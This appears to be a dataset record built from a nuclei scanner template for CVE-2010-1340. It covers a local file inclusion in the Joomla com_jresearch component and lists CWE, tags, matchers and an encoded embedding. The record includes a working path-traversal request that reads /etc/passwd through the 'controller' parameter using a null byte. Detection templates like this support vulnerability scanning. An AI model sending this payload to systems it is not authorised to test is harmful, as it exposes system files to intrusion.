# Slot: 781ac3feaff6b9ef
## Domain
security/nuclei/medium

## Invariant
Joomla! Component com_jresearch - 'Controller' Local File Inclusion

## Context
tags: cve2010, cve, joomla, lfi, edb, packetstorm, joomla-research, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1340.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_jresearch&controller=../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
7+gAAiDsBP/58gUCBAwQC/MUBgMQ/hb69AD67gTJB/EBAAT/8AP3AwAE/wHz7AoFEAAJ6fcMBQUKBvoG/xHCFw4P+vX3BOoGBx4Q/gEN+AH2A/73AQwCFAz/+eYe/N8BCP/nf/Xz//QBDgL7BwIKAfrdDewG/f/8D/cRCAkEABIMEfQSBAX2/wUJCATyAvbu/g7vCvr9BhzyIf0CBAML+wDpBi352OkQC/P4DQv8APz+Jf0JBQbrGvn9+fn3Cdv37PwT/ADnDtUuFf4P2Pn/9P368v4NBN8P6hUcDPIK/ZYO/vr65QkH8v8TDvbu+Qwa7+4C+/7xDA30NA8K8A8d/+8G7u8YDRUFAAbbB/7+/grp+wbtDA74+/r4DhIOAfAHCAQFJwnsHf7+Agf59gYI+/oGC/wC8voT/fn27fkU9aYHFQD4BQjp7gz/Bf/8AhEGAR3t+w8/DfcM+/X+/OsEFwMTC/gBBfbdGfD5+uL48wb7EAL1+g8FCubuAhIACf3r

## Metadata
- source: marked
- severity: medium
